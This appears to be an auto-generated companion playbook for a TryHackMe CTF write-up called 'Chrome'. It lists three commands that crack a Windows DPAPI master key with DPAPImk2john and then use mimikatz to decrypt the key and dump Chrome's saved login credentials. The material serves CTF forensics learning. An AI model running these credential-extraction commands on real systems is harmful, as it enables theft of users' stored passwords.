# Chrome

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8610FA0746D031EB`
> Repository: ChrisPritchard/ctf-writeups
> Original path: tryhackme-rooms/chrome.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/chrome.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `memory_forensics`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Public tryhackme write-up for Chrome.

## Concept

Reproduce the documented solution for Chrome and recover the flag.

## Objective

Reproduce the documented solution for Chrome and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

strings, file, wireshark, john, cyberchef

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** DPAPImk2john -mk AppData/Roaming/Microsoft/Protect/S-1-5-21-3854677062-280096443-3674533662-1001/8c6b6187-8eaa-48bd-be16-98212a441580 -S S-1-5-21-3854677062-280096443-3674533662-1001 -c local

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** dpapi::masterkey /in:"\AppData\Roaming\Microsoft\Protect\S-1-5-21-3854677062-280096443-3674533662-1001\8c6b6187-8eaa-48bd-be16-98212a441580" /sid:S-1-5-21-3854677062-280096443-3674533662-1001 /password:<REDACTED_SECRET> /protected

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** dpapi::chrome /in:"\AppData\Local\Google\Chrome\User Data\Default\Login Data" /unprotect /state:"\AppData\Local\Google\Chrome\User Data\Local State"

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `tryhackme-rooms/chrome.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/chrome.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
